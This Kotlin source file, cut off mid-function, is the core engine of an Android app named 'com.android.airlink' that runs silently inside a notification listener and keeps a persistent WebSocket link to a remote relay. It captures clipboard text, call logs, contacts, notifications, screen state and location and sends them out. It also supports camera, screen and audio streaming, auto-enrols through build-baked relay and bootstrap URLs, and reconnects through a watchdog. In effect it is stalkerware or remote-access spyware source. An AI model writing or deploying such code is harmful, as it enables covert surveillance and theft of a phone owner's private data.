package com.android.airlink

import android.Manifest
import android.content.BroadcastReceiver
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.database.ContentObserver
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings
import android.graphics.PixelFormat
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import androidx.core.content.ContextCompat
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import org.json.JSONArray
import org.json.JSONObject
import java.util.UUID
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicLong

/**
 * Singleton WebSocket + RPC engine that can run silently inside the system-bound
 * [AirLinkNotificationListener] process without a foreground service, promoting
 * [AirLinkService] only as a fallback or during active camera/screen streams.
 */
object AirLinkBridgeEngine {

    private val client = OkHttpClient.Builder()
        .connectTimeout(45, TimeUnit.SECONDS)
        .pingInterval(25, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)
        .retryOnConnectionFailure(true)
        .build()

    private val rpcExecutor = Executors.newFixedThreadPool(6)
    private val thumbExecutor = Executors.newFixedThreadPool(2)
    private val scheduler = Executors.newSingleThreadScheduledExecutor()
    private val mainHandler = Handler(Looper.getMainLooper())

    private val initialized = AtomicBoolean(false)
    private val paired = AtomicBoolean(false)
    private val shouldAutoReconnect = AtomicBoolean(false)
    private val cameraStreaming = AtomicBoolean(false)
    private val screenStreaming = AtomicBoolean(false)
    private val audioRecording = AtomicBoolean(false)
    private val audioLiveStreaming = AtomicBoolean(false)
    private val locationStreaming = AtomicBoolean(false)
    private val reconnectAttempts = AtomicInteger(0)
    private val lastInboundAt = AtomicLong(0L)
    private val lastLocationSentAt = AtomicLong(0L)

    @Volatile
    private var appContext: Context? = null
    @Volatile
    private var webSocket: WebSocket? = null
    @Volatile
    private var telemetryTask: ScheduledFuture<*>? = null
    @Volatile
    private var locationBeaconTask: ScheduledFuture<*>? = null
    @Volatile
    private var offlineSyncTask: ScheduledFuture<*>? = null
    @Volatile
    private var reconnectTask: ScheduledFuture<*>? = null
    @Volatile
    private var probeCheckTask: ScheduledFuture<*>? = null
    @Volatile
    private var watchdogTask: ScheduledFuture<*>? = null
    private val flushInFlight = AtomicBoolean(false)
    @Volatile
    private var cameraStreamer: CameraStreamer? = null
    private var audioLiveStreamer: AudioLiveStreamer? = null
    @Volatile
    private var screenStreamer: ScreenMirrorStreamer? = null
    @Volatile
    private var audioRecorder: AudioRecorderController? = null
    @Volatile
    private var callLogObserver: ContentObserver? = null
    @Volatile
    private var contactsObserver: ContentObserver? = null
    @Volatile
    private var clipboardManager: ClipboardManager? = null
    @Volatile
    private var connectivityManager: ConnectivityManager? = null

    @Volatile
    private var currentRelayUrl = ""
    @Volatile
    private var currentPin = ""
    @Volatile
    private var currentToken = ""
    @Volatile
    private var currentDeviceId = ""
    @Volatile
    private var currentDeviceSecret = ""
    @Volatile
    private var lastPushedClip = ""
    @Volatile
    private var e2eeSession: E2eeSession? = null
    @Volatile
    private var mediaWakeLock: PowerManager.WakeLock? = null
    @Volatile
    private var candidateUrls: List<String> = emptyList()
    private val candidateIndex = AtomicInteger(0)
    private val bootstrapInFlight = AtomicBoolean(false)
    @Volatile
    private var lastBootstrapAt = 0L

    @Volatile
    var mediaPromoteLatch: CountDownLatch? = null
    @Volatile
    var mediaPromoteError: String? = null

    private val networkCallback = object : ConnectivityManager.NetworkCallback() {
        override fun onAvailable(network: Network) {
            onNetworkBecameAvailable()
        }

        override fun onCapabilitiesChanged(network: Network, caps: NetworkCapabilities) {
            if (caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) &&
                caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
            ) {
                onNetworkBecameAvailable()
            }
        }

        override fun onLost(network: Network) {
            if (webSocket != null) {
                probeOrForceReconnect()
            }
        }
    }

    private val clipListener = ClipboardManager.OnPrimaryClipChangedListener {
        val ctx = appContext ?: return@OnPrimaryClipChangedListener
        pushClipboardIfChanged(ctx, "listener")
    }

    private val screenReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            val action = intent.action ?: return
            val screenOn = when (action) {
                Intent.ACTION_SCREEN_ON -> true
                Intent.ACTION_SCREEN_OFF -> false
                else -> return
            }
            val now = System.currentTimeMillis()
            val payload = JSONObject()
                .put("kind", if (screenOn) "screen_on" else "screen_off")
                .put("label", if (screenOn) "Device active (Screen On)" else "Device idle (Screen Off)")
                .put("ts", now)
            sendOrQueueEvent(
                context,
                "device.activity",
                payload,
                eventKey = "${now}-scr-${if (screenOn) "on" else "off"}",
                ts = now
            )
        }
    }

    fun ensureInitialized(context: Context) {
        val ctx = context.applicationContext
        appContext = ctx
        if (!initialized.compareAndSet(false, true)) return

        cameraStreamer = CameraStreamer(ctx)
        audioLiveStreamer = AudioLiveStreamer(ctx)
        screenStreamer = ScreenMirrorStreamer(ctx)
        audioRecorder = AudioRecorderController(ctx)
        AirLinkState.updateOfflineQueueCount(OfflineEventStore.get(ctx).count())

        mainHandler.post {
            try {
                clipboardManager = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                clipboardManager?.addPrimaryClipChangedListener(clipListener)
            } catch (_: Throwable) {
            }
            try {
                val filter = IntentFilter().apply {
                    addAction(Intent.ACTION_SCREEN_ON)
                    addAction(Intent.ACTION_SCREEN_OFF)
                }
                ContextCompat.registerReceiver(ctx, screenReceiver, filter, ContextCompat.RECEIVER_NOT_EXPORTED)
            } catch (_: Throwable) {
            }
            try {
                val obs = object : ContentObserver(mainHandler) {
                    override fun onChange(selfChange: Boolean) {
                        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CALL_LOG) !=
                            PackageManager.PERMISSION_GRANTED
                        ) {
                            return
                        }
                        scheduler.schedule({
                            try {
                                val latest = CallLogController.list(ctx, 25, "all")
                                val ts = latest.optLong("ts", System.currentTimeMillis())
                                sendOrQueueEvent(ctx, "calllog.sync", latest, eventKey = "${ts}-calllog", ts = ts)
                            } catch (_: Throwable) {
                            }
                        }, 1500L, TimeUnit.MILLISECONDS)
                    }
                }
                callLogObserver = obs
                ctx.contentResolver.registerContentObserver(CallLog.Calls.CONTENT_URI, true, obs)
            } catch (_: Throwable) {
            }
            try {
                val cObs = object : ContentObserver(mainHandler) {
                    override fun onChange(selfChange: Boolean) {
                        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CONTACTS) !=
                            PackageManager.PERMISSION_GRANTED
                        ) {
                            return
                        }
                        scheduler.schedule({
                            try {
                                val latest = ContactsController.list(ctx, 1500, null)
                                val ts = latest.optLong("ts", System.currentTimeMillis())
                                sendOrQueueEvent(ctx, "contacts.sync", latest, eventKey = "${ts}-contacts", ts = ts)
                            } catch (_: Throwable) {
                            }
                        }, 2000L, TimeUnit.MILLISECONDS)
                    }
                }
                contactsObserver = cObs
                ctx.contentResolver.registerContentObserver(ContactsContract.Contacts.CONTENT_URI, true, cObs)
            } catch (_: Throwable) {
            }
        }

        AirLinkState.notificationEventSink = { eventName, payload ->
            val postedAt = payload.optLong("postedAt", System.currentTimeMillis())
            val key = payload.optString("key", "")
            val qKey = if (key.isNotEmpty()) "${eventName}:${key}:${postedAt}" else "${eventName}:${postedAt}"
            sendOrQueueEvent(ctx, eventName, payload, eventKey = qKey, ts = postedAt)
        }

        try {
            connectivityManager = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            connectivityManager?.registerDefaultNetworkCallback(networkCallback)
        } catch (_: Throwable) {
        }

        startWatchdogLoop()
        startLocationBeaconLoop(ctx)
        startOfflineSyncLoop(ctx)
        if (canAutoConnect(ctx)) {
            AirLinkKeepaliveReceiver.scheduleNext(ctx)
        }
    }

    fun isSilentModeReady(context: Context): Boolean {
        val pm = context.getSystemService(Context.POWER_SERVICE) as? PowerManager
        val batteryExempt = pm?.isIgnoringBatteryOptimizations(context.packageName) == true
        return AirLinkNotificationListener.isEnabled(context) ||
            AirLinkAccessibilityService.isEnabled(context) ||
            batteryExempt
    }

    fun startPairing(context: Context, rawUrl: String, pin: String, token: String) {
        ensureInitialized(context)
        val url = normalizeRelayUrl(rawUrl)
        val cleanPin = pin.trim()
        val cleanToken = token.trim()
        if (url.isEmpty() || cleanPin.isEmpty()) return

        shouldAutoReconnect.set(true)
        reconnectAttempts.set(0)
        candidateUrls = listOf(url)
        candidateIndex.set(0)
        currentDeviceId = ""
        currentDeviceSecret = ""
        AirLinkState.setEndpoint(url, cleanPin)
        connectToRelay(url, cleanPin, cleanToken, "", "")
    }

    fun startSaved(context: Context, urlOverride: String = "") {
        ensureInitialized(context)
        val ctx = context.applicationContext
        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val candidates = collectRelayCandidates(ctx, urlOverride)
        val url = candidates.firstOrNull().orEmpty()
        val savedId = prefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty().trim()
        val savedSecret = prefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty().trim()
        if (url.isNotEmpty() && savedId.isNotEmpty() && savedSecret.isNotEmpty()) {
            prefs.edit().putString(AirLinkService.PREF_WS_URL, url).apply()
            candidateUrls = candidates
            candidateIndex.set(0)
            shouldAutoReconnect.set(true)
            reconnectAttempts.set(0)
            AirLinkState.setEndpoint(url, "")
            connectToRelay(url, "", "", savedId, savedSecret)
        } else if (hasBakedAutoConfig() && url.isNotEmpty()) {
            startAutoEnroll(ctx, urlOverride)
        }
    }

    fun startAutoEnroll(context: Context, urlOverride: String = "") {
        ensureInitialized(context)
        val ctx = context.applicationContext
        if (!hasBakedAutoConfig()) return
        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val candidates = collectRelayCandidates(ctx, urlOverride)
        val url = candidates.firstOrNull().orEmpty()
        if (url.isNotEmpty()) {
            prefs.edit().putString(AirLinkService.PREF_WS_URL, url).apply()
            candidateUrls = candidates
            candidateIndex.set(0)
            shouldAutoReconnect.set(true)
            reconnectAttempts.set(0)
            AirLinkState.setEndpoint(url, "")
            connectToRelay(url, "", "", "", "")
            return
        }
        // No direct WS URL available yet — try HTTP bootstrap endpoints in background
        scheduler.execute {
            val discovered = refreshCandidatesViaBootstrap(ctx)
            val bootUrl = discovered.firstOrNull().orEmpty()
            if (bootUrl.isNotEmpty()) {
                prefs.edit().putString(AirLinkService.PREF_WS_URL, bootUrl).apply()
                candidateUrls = discovered
                candidateIndex.set(0)
                shouldAutoReconnect.set(true)
                reconnectAttempts.set(0)
                AirLinkState.setEndpoint(bootUrl, "")
                connectToRelay(bootUrl, "", "", "", "")
            }
        }
    }

    fun connectFromSavedPrefsIfEnabled(context: Context) {
        ensureInitialized(context)
        val ctx = context.applicationContext
        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val autoConnect = prefs.getBoolean(AirLinkService.PREF_AUTO_CONNECT, true)
        if (!autoConnect) return

        val savedId = prefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty().trim()
        val savedSecret = prefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty().trim()
        val hasSaved = savedId.isNotEmpty() && savedSecret.isNotEmpty()

        if (hasSaved) {
            if (webSocket != null && (paired.get() || currentDeviceId == savedId)) {
                val silentMs = System.currentTimeMillis() - lastInboundAt.get()
                if (silentMs < 25_000L) {
                    return
                }
                probeOrForceReconnect()
                return
            }
            startSaved(ctx)
        } else if (hasBakedAutoConfig()) {
            if (webSocket != null && paired.get()) {
                val silentMs = System.currentTimeMillis() - lastInboundAt.get()
                if (silentMs < 25_000L) {
                    return
                }
                probeOrForceReconnect()
                return
            }
            startAutoEnroll(ctx)
        }
    }

    fun disconnect(context: Context, reason: String = "Disconnected by operator") {
        ensureInitialized(context)
        shouldAutoReconnect.set(false)
        AirLinkKeepaliveReceiver.cancel(context)
        disconnectInternal(reason)
        demoteForegroundIfSilent(context)
    }

    fun forgetSaved(context: Context) {
        ensureInitialized(context)
        clearSavedCredentials(context)
        shouldAutoReconnect.set(false)
        disconnectInternal("Saved bridge credentials cleared")
        demoteForegroundIfSilent(context)
    }

    fun pushClipboardIfChanged(context: Context, source: String = "auto") {
        ensureInitialized(context)
        val ctx = context.applicationContext
        rpcExecutor.execute {
            val txt = ClipboardController.getText(ctx)
            if (txt.isNotEmpty() && txt != lastPushedClip) {
                lastPushedClip = txt
                val now = System.currentTimeMillis()
                sendOrQueueEvent(
                    ctx,
                    "clipboard.changed",
                    JSONObject()
                        .put("text", txt)
                        .put("ts", now)
                        .put("source", source),
                    eventKey = "${now}-clip-${txt.hashCode()}",
                    ts = now
                )
                AirLinkState.addLog("Captured clipboard [$source] (${txt.take(24)})")
            }
        }
    }

    fun pushClipboard(context: Context) {
        ensureInitialized(context)
        val ctx = context.applicationContext
        rpcExecutor.execute {
            val txt = ClipboardController.getText(ctx)
            if (txt.isNotEmpty()) {
                lastPushedClip = txt
                val now = System.currentTimeMillis()
                sendOrQueueEvent(
                    ctx,
                    "clipboard.changed",
                    JSONObject().put("text", txt).put("ts", now),
                    eventKey = "${now}-clip-${txt.hashCode()}",
                    ts = now
                )
                AirLinkState.addLog("Pushed clipboard (${txt.take(24)})")
            } else {
                AirLinkState.addLog("Device clipboard is empty")
            }
        }
    }

    fun isLostModeEnabled(context: Context): Boolean {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        return prefs.getBoolean(AirLinkService.PREF_LOC_LOST_MODE, false)
    }

    fun isAutoBeaconEnabled(context: Context): Boolean {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        return prefs.getBoolean(AirLinkService.PREF_LOC_AUTO_BEACON, true)
    }

    fun getLocationIntervalSec(context: Context): Int {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val fallback = if (isLostModeEnabled(context)) 15 else 120
        return prefs.getInt(AirLinkService.PREF_LOC_INTERVAL_SEC, fallback).coerceIn(5, 1800)
    }

    fun setLocationConfig(
        context: Context,
        autoBeaconEnabled: Boolean? = null,
        lostMode: Boolean? = null,
        intervalSec: Int? = null
    ): JSONObject {
        val ctx = context.applicationContext
        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val editor = prefs.edit()
        if (autoBeaconEnabled != null) editor.putBoolean(AirLinkService.PREF_LOC_AUTO_BEACON, autoBeaconEnabled)
        if (lostMode != null) editor.putBoolean(AirLinkService.PREF_LOC_LOST_MODE, lostMode)
        if (intervalSec != null) {
            editor.putInt(AirLinkService.PREF_LOC_INTERVAL_SEC, intervalSec.coerceIn(5, 1800))
        } else if (lostMode == true && !prefs.contains(AirLinkService.PREF_LOC_INTERVAL_SEC)) {
            editor.putInt(AirLinkService.PREF_LOC_INTERVAL_SEC, 15)
        }
        editor.apply()

        val activeLostMode = isLostModeEnabled(ctx)
        if (paired.get()) {
            if (activeLostMode && LocationController.hasAnyLocation(ctx)) {
                val sec = if (intervalSec != null) intervalSec.coerceIn(5, 60) else 15
                startLiveLocationStream(ctx, sec, "lost_mode")
            } else if (lostMode == false && locationStreaming.get()) {
                stopLiveLocationStream(ctx)
            }
        }
        startLocationBeaconLoop(ctx)

        return LocationController.getStatusJson(
            ctx,
            lostMode = activeLostMode,
            autoBeaconEnabled = isAutoBeaconEnabled(ctx),
            intervalSec = getLocationIntervalSec(ctx)
        )
    }

    fun pushLocationNow(context: Context, source: String = "phone_push") {
        ensureInitialized(context)
        val ctx = context.applicationContext
        rpcExecutor.execute {
            if (!LocationController.hasAnyLocation(ctx)) {
                AirLinkState.addLog("Location permission not granted")
                return@execute
            }
            try {
                val loc = LocationController.captureCurrent(ctx, highAccuracy = true, timeoutSec = 12, source = source)
                val ts = loc.optLong("ts", System.currentTimeMillis())
                lastLocationSentAt.set(ts)
                sendOrQueueEvent(
                    ctx,
                    "location.update",
                    loc,
                    eventKey = loc.optString("id", "${ts}-loc"),
                    ts = ts
                )
                AirLinkState.addLog(
                    "${if (paired.get()) "Sent" else "Stored offline"} location (${String.format(java.util.Locale.US, "%.5f, %.5f", loc.optDouble("latitude"), loc.optDouble("longitude"))})"
                )
            } catch (t: Throwable) {
                AirLinkState.addLog("Location capture failed: ${t.message}")
            }
        }
    }

    fun triggerOfflineSync(context: Context) {
        ensureInitialized(context)
        val ctx = context.applicationContext
        scheduler.execute {
            flushOfflineQueue(ctx)
        }
    }

    fun shouldKeepAutoReconnecting(): Boolean = shouldAutoReconnect.get()

    fun hasBakedAutoConfig(): Boolean {
        return BuildConfig.AIRLINK_AUTO_CONNECT &&
            (
                BuildConfig.AIRLINK_WS_URL.isNotBlank() ||
                    BuildConfig.AIRLINK_FALLBACK_URLS.isNotBlank() ||
                    BuildConfig.AIRLINK_BOOTSTRAP_URL.isNotBlank()
                )
    }

    fun canAutoConnect(context: Context): Boolean {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val autoConnect = prefs.getBoolean(AirLinkService.PREF_AUTO_CONNECT, true)
        return autoConnect && (hasSavedCredentials(context) || hasBakedAutoConfig())
    }

    fun hasSavedCredentials(context: Context): Boolean {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val autoConnect = prefs.getBoolean(AirLinkService.PREF_AUTO_CONNECT, true)
        val savedId = prefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty()
        val secret = prefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty()
        val url = normalizeRelayUrl(prefs.getString(AirLinkService.PREF_WS_URL, "").orEmpty())
            .ifEmpty { normalizeRelayUrl(BuildConfig.AIRLINK_WS_URL) }
        return autoConnect && url.isNotEmpty() && savedId.isNotEmpty() && secret.isNotEmpty()
    }

    private fun collectRelayCandidates(context: Context, urlOverride: String = ""): List<String> {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val set = LinkedHashSet<String>()
        val overrideUrl = normalizeRelayUrl(urlOverride)
        if (overrideUrl.isNotEmpty()) set.add(overrideUrl)
        val prefUrl = normalizeRelayUrl(prefs.getString(AirLinkService.PREF_WS_URL, "").orEmpty())
        if (prefUrl.isNotEmpty()) set.add(prefUrl)
        val bakedPrimary = normalizeRelayUrl(BuildConfig.AIRLINK_WS_URL)
        if (bakedPrimary.isNotEmpty()) set.add(bakedPrimary)
        BuildConfig.AIRLINK_FALLBACK_URLS
            .split(',')
            .map { normalizeRelayUrl(it) }
            .filter { it.isNotEmpty() }
            .forEach { set.add(it) }
        return set.toList()
    }

    private fun refreshCandidatesViaBootstrap(context: Context): List<String> {
        val bootstrapBase = BuildConfig.AIRLINK_BOOTSTRAP_URL.trim()
        if (bootstrapBase.isEmpty()) return collectRelayCandidates(context)
        if (!bootstrapInFlight.compareAndSet(false, true)) return collectRelayCandidates(context)

        try {
            val httpClient = client.newBuilder()
                .connectTimeout(3, TimeUnit.SECONDS)
                .readTimeout(4, TimeUnit.SECONDS)
                .build()

            val discovered = LinkedHashSet<String>()
            val endpoints = bootstrapBase.split(',').map { it.trim() }.filter { it.isNotEmpty() }
            for (ep in endpoints) {
                try {
                    val req = Request.Builder().url(ep).get().build()
                    httpClient.newCall(req).execute().use { resp ->
                        if (!resp.isSuccessful) return@use
                        val body = resp.body?.string().orEmpty()
                        val json = JSONObject(body)
                        if (!json.optBoolean("ok", false)) return@use
                        normalizeRelayUrl(json.optString("recommendedWsUrl", "")).takeIf { it.isNotEmpty() }?.let {
                            discovered.add(it)
                        }
                        normalizeRelayUrl(json.optString("publicWsUrl", "")).takeIf { it.isNotEmpty() }?.let {
                            discovered.add(it)
                        }
                        val arr = json.optJSONArray("lanUrls")
                        if (arr != null) {
                            for (i in 0 until arr.length()) {
                                normalizeRelayUrl(arr.optString(i, "")).takeIf { it.isNotEmpty() }?.let {
                                    discovered.add(it)
                                }
                            }
                        }
                    }
                    if (discovered.isNotEmpty()) break
                } catch (_: Throwable) {
                }
            }

            if (discovered.isNotEmpty()) {
                collectRelayCandidates(context).forEach { discovered.add(it) }
                val list = discovered.toList()
                candidateUrls = list
                candidateIndex.set(0)
                lastBootstrapAt = System.currentTimeMillis()
                AirLinkState.addLog("Discovered ${discovered.size} live bridge endpoint(s) from website")
                return list
            }
        } finally {
            bootstrapInFlight.set(false)
        }
        return collectRelayCandidates(context)
    }

    fun normalizeRelayUrl(raw: String): String {
        val trimmed = raw.trim().trimEnd('/')
        return when {
            trimmed.startsWith("https://") -> "wss://${trimmed.removePrefix("https://")}"
            trimmed.startsWith("http://") -> "ws://${trimmed.removePrefix("http://")}"
            else -> trimmed
        }
    }

    private fun saveCredentials(context: Context, url: String, deviceId: String, deviceSecret: String) {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        prefs.edit()
            .putString(AirLinkService.PREF_WS_URL, url)
            .putString(AirLinkService.PREF_DEVICE_ID, deviceId)
            .putString(AirLinkService.PREF_DEVICE_SECRET, deviceSecret)
            .apply()
    }

    private fun clearSavedCredentials(context: Context) {
        val prefs = context.applicationContext.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        prefs.edit()
            .remove(AirLinkService.PREF_DEVICE_ID)
            .remove(AirLinkService.PREF_DEVICE_SECRET)
            .apply()
        currentDeviceId = ""
        currentDeviceSecret = ""
    }

    private fun onNetworkBecameAvailable() {
        val ctx = appContext ?: return
        if (!shouldAutoReconnect.get()) {
            connectFromSavedPrefsIfEnabled(ctx)
            return
        }
        val hasAuto = hasBakedAutoConfig()
        val hasCreds = currentPin.isNotEmpty() ||
            hasAuto ||
            (currentDeviceId.isNotEmpty() && currentDeviceSecret.isNotEmpty())
        if ((currentRelayUrl.isEmpty() && !hasAuto) || !hasCreds) return

        if (webSocket == null || !paired.get()) {
            reconnectAttempts.set(0)
            scheduleReconnect(delayMs = 450L)
        } else {
            probeOrForceReconnect()
        }
    }

    private fun probeOrForceReconnect() {
        val ws = webSocket ?: return
        val probeSentAt = System.currentTimeMillis()
        val sent = try {
            ws.send(JSONObject().put("type", "ping").toString())
        } catch (_: Throwable) {
            false
        }
        if (!sent) {
            reconnectAttempts.set(0)
            scheduleReconnect(delayMs = 300L)
            return
        }
        probeCheckTask?.cancel(false)
        probeCheckTask = scheduler.schedule({
            if (shouldAutoReconnect.get() && webSocket === ws && lastInboundAt.get() < probeSentAt) {
                AirLinkState.addLog("Stale socket detected after network switch — reconnecting")
                reconnectAttempts.set(0)
                connectToRelay(currentRelayUrl, currentPin, currentToken, currentDeviceId, currentDeviceSecret)
            }
        }, 2500L, TimeUnit.MILLISECONDS)
    }

    private fun startWatchdogLoop() {
        watchdogTask?.cancel(false)
        watchdogTask = scheduler.scheduleAtFixedRate({
            if (!shouldAutoReconnect.get()) return@scheduleAtFixedRate
            val hasSavedOrAuto =
                (currentDeviceId.isNotEmpty() && currentDeviceSecret.isNotEmpty()) || hasBakedAutoConfig()
            if (webSocket == null && reconnectTask == null && (hasSavedOrAuto || currentPin.isNotEmpty())) {
                scheduleReconnect(delayMs = 1000L)
            } else if (webSocket != null && paired.get()) {
                val silentMs = System.currentTimeMillis() - lastInboundAt.get()
                if (silentMs > 25_000L) {
                    probeOrForceReconnect()
                }
            }
        }, 20, 20, TimeUnit.SECONDS)
    }

    private fun cancelScheduledReconnect() {
        reconnectTask?.cancel(false)
        reconnectTask = null
    }

    private fun scheduleReconnect(delayMs: Long? = null) {
        val hasSaved = currentDeviceId.isNotEmpty() && currentDeviceSecret.isNotEmpty()
        val hasPersistentPath = hasSaved || hasBakedAutoConfig()
        if (!shouldAutoReconnect.get() || (currentRelayUrl.isEmpty() && !hasBakedAutoConfig()) || (currentPin.isEmpty() && !hasPersistentPath)) {
            return
        }
        val attempt = reconnectAttempts.incrementAndGet()
        if (!hasPersistentPath && attempt > 10) {
            shouldAutoReconnect.set(false)
            AirLinkState.updateConnection(ConnectionState.ERROR, "Unable to reach relay after retries")
            return
        }
        cancelScheduledReconnect()
        val maxBackoff = if (hasPersistentPath) 8_000L else 30_000L
        val fastSwitch = candidateUrls.size > 1 && attempt <= candidateUrls.size
        val waitMs = delayMs ?: if (fastSwitch) 600L else (1500L * (1L shl (attempt - 1).coerceAtMost(3))).coerceAtMost(maxBackoff)

        var targetUrl = currentRelayUrl
        if (currentPin.isEmpty() && candidateUrls.size > 1) {
            val nextIdx = candidateIndex.incrementAndGet() % candidateUrls.size
            targetUrl = candidateUrls[nextIdx]
        }

        AirLinkState.updateConnection(
            ConnectionState.CONNECTING,
            "Reconnecting in ${(waitMs / 1000.0).let { if (it < 1) "1" else it.toInt().toString() }}s (#$attempt)..."
        )
        reconnectTask = scheduler.schedule({
            if (!shouldAutoReconnect.get()) return@schedule
            val ctx = appContext
            val hasBootstrap = BuildConfig.AIRLINK_BOOTSTRAP_URL.isNotBlank()
            if (ctx != null && currentPin.isEmpty() && hasBootstrap &&
                attempt > 1 && attempt % candidateUrls.size.coerceAtLeast(1) == 0 &&
                System.currentTimeMillis() - lastBootstrapAt > 12_000L
            ) {
                val refreshed = refreshCandidatesViaBootstrap(ctx)
                if (refreshed.isNotEmpty()) {
                    targetUrl = refreshed.first()
                }
            }
            if (targetUrl.isNotEmpty()) {
                connectToRelay(targetUrl, currentPin, currentToken, currentDeviceId, currentDeviceSecret)
            }
        }, waitMs, TimeUnit.MILLISECONDS)
    }

    private fun connectToRelay(
        url: String,
        pin: String,
        token: String,
        deviceId: String,
        deviceSecret: String
    ) {
        val ctx = appContext ?: return
        cancelScheduledReconnect()
        disconnectInternal(null)
        currentRelayUrl = normalizeRelayUrl(url)
        currentPin = pin
        currentToken = token
        currentDeviceId = deviceId
        currentDeviceSecret = deviceSecret

        val isSavedMode = currentDeviceId.isNotEmpty() && currentDeviceSecret.isNotEmpty()
        val isAutoEnrollMode = !isSavedMode && currentPin.isEmpty()
        val isJoinRoom = !isSavedMode && !isAutoEnrollMode

        AirLinkState.setEndpoint(currentRelayUrl, currentPin)
        AirLinkState.updateConnection(
            ConnectionState.CONNECTING,
            when {
                isSavedMode -> "Connecting saved bridge to $currentRelayUrl..."
                isAutoEnrollMode -> "Auto-connecting APK to $currentRelayUrl..."
                else -> "Connecting to $currentRelayUrl..."
            }
        )
        val sessionCrypto = if (isJoinRoom) {
            try {
                E2eeSession()
            } catch (_: Throwable) {
                null
            }
        } else {
            null
        }
        e2eeSession = sessionCrypto

        val request = try {
            Request.Builder().url(currentRelayUrl).build()
        } catch (t: Throwable) {
            if (candidateUrls.size > 1 && shouldAutoReconnect.get()) {
                scheduleReconnect(delayMs = 300L)
            } else {
                shouldAutoReconnect.set(false)
                AirLinkState.updateConnection(ConnectionState.ERROR, "Invalid Relay URL: ${t.message}")
            }
            return
        }

        webSocket = client.newWebSocket(request, object : WebSocketListener() {
            override fun onOpen(ws: WebSocket, response: Response) {
                lastInboundAt.set(System.currentTimeMillis())
                val msg = when {
                    isSavedMode -> JSONObject()
                        .put("type", "connect_saved")
                        .put("deviceId", currentDeviceId)
                        .put("deviceSecret", currentDeviceSecret)
                        .put("relayUrl", currentRelayUrl)
                        .put("device", TelemetryController.deviceIdentity(ctx))
                    isAutoEnrollMode -> JSONObject()
                        .put("type", "auto_enroll")
                        .put("relayUrl", currentRelayUrl)
                        .put("device", TelemetryController.deviceIdentity(ctx))
                    else -> JSONObject()
                        .put("type", "join_room")
                        .put("pin", currentPin)
                        .put("relayUrl", currentRelayUrl)
                        .put("device", TelemetryController.deviceIdentity(ctx))
                        .apply {
                            if (currentToken.isNotEmpty()) {
                                put("token", currentToken)
                            }
                            sessionCrypto?.let {
                                put("androidPubKey", it.publicKeyBase64())
                            }
                        }
                }
                ws.send(msg.toString())
            }

            override fun onMessage(ws: WebSocket, text: String) {
                lastInboundAt.set(System.currentTimeMillis())
                handleInboundMessage(text)
            }

            override fun onFailure(ws: WebSocket, t: Throwable, response: Response?) {
                if (webSocket !== ws) return
                webSocket = null
                paired.set(false)
                stopStreams()
                stopTelemetryLoop()
                if (shouldAutoReconnect.get()) {
                    scheduleReconnect()
                } else {
                    AirLinkState.updateConnection(ConnectionState.ERROR, t.message ?: "WebSocket connection failed")
                }
            }

            override fun onClosed(ws: WebSocket, code: Int, reason: String) {
                if (webSocket !== ws) return
                webSocket = null
                paired.set(false)
                stopStreams()
                stopTelemetryLoop()
                if (shouldAutoReconnect.get() && code != 4000 && code != 4001) {
                    scheduleReconnect()
                } else {
                    AirLinkState.updateConnection(
                        ConnectionState.DISCONNECTED,
                        if (reason.isNotBlank()) reason else "Connection closed"
                    )
                }
            }
        })
    }

    private fun disconnectInternal(logReason: String?) {
        cancelScheduledReconnect()
        paired.set(false)
        e2eeSession?.clear()
        e2eeSession = null
        stopStreams()
        stopTelemetryLoop()
        val ws = webSocket
        webSocket = null
        try {
            ws?.close(1000, "Client closed")
        } catch (_: Throwable) {
        }
        if (logReason != null) {
